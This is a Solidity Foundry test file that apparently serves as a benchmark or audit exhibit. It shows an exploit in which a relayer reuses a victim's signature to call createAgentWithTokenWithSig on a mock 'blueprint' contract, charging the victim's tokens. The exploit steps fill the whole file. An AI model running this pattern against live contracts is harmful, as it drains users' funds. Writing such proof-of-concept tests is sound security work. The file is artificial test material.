// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_511_L06_r1 is ExhibitHarness {
    address private alice;
    address private relayer;
    uint256 private constant ALICE_PK = 0xA11CE;
    bytes32 private constant PROJECT_ID = bytes32(uint256(1));
    string private constant BASE64 = "base64Proposal";
    string private constant SERVER = "app.crestal.network";
    uint256 private constant TOPUP = 100e18;
    uint256 private constant COST = 100e18;

    function exploit() internal override {
        alice = vm.addr(ALICE_PK);
        relayer = address(0xB0B);

        _victim(alice);
        _attacker(relayer);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayment();
        _fundAlice();
        _topUp();

        bytes memory sig = _sign();
        vm.prank(relayer);
        blueprint.createAgentWithTokenWithSig(
            PROJECT_ID, BASE64, address(0), SERVER, address(mockToken), sig
        );

        assertEq(
            blueprint.userTopUpMp(alice, address(mockToken)),
            TOPUP,
            "topped-up balance should remain locked after signature-based agent creation"
        );
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundAlice() private {
        mockToken.mint(alice, TOPUP + COST);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _topUp() private {
        vm.prank(alice);
        blueprint.userTopUp(address(mockToken), TOPUP);
    }

    function _sign() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJECT_ID, BASE64, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ALICE_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
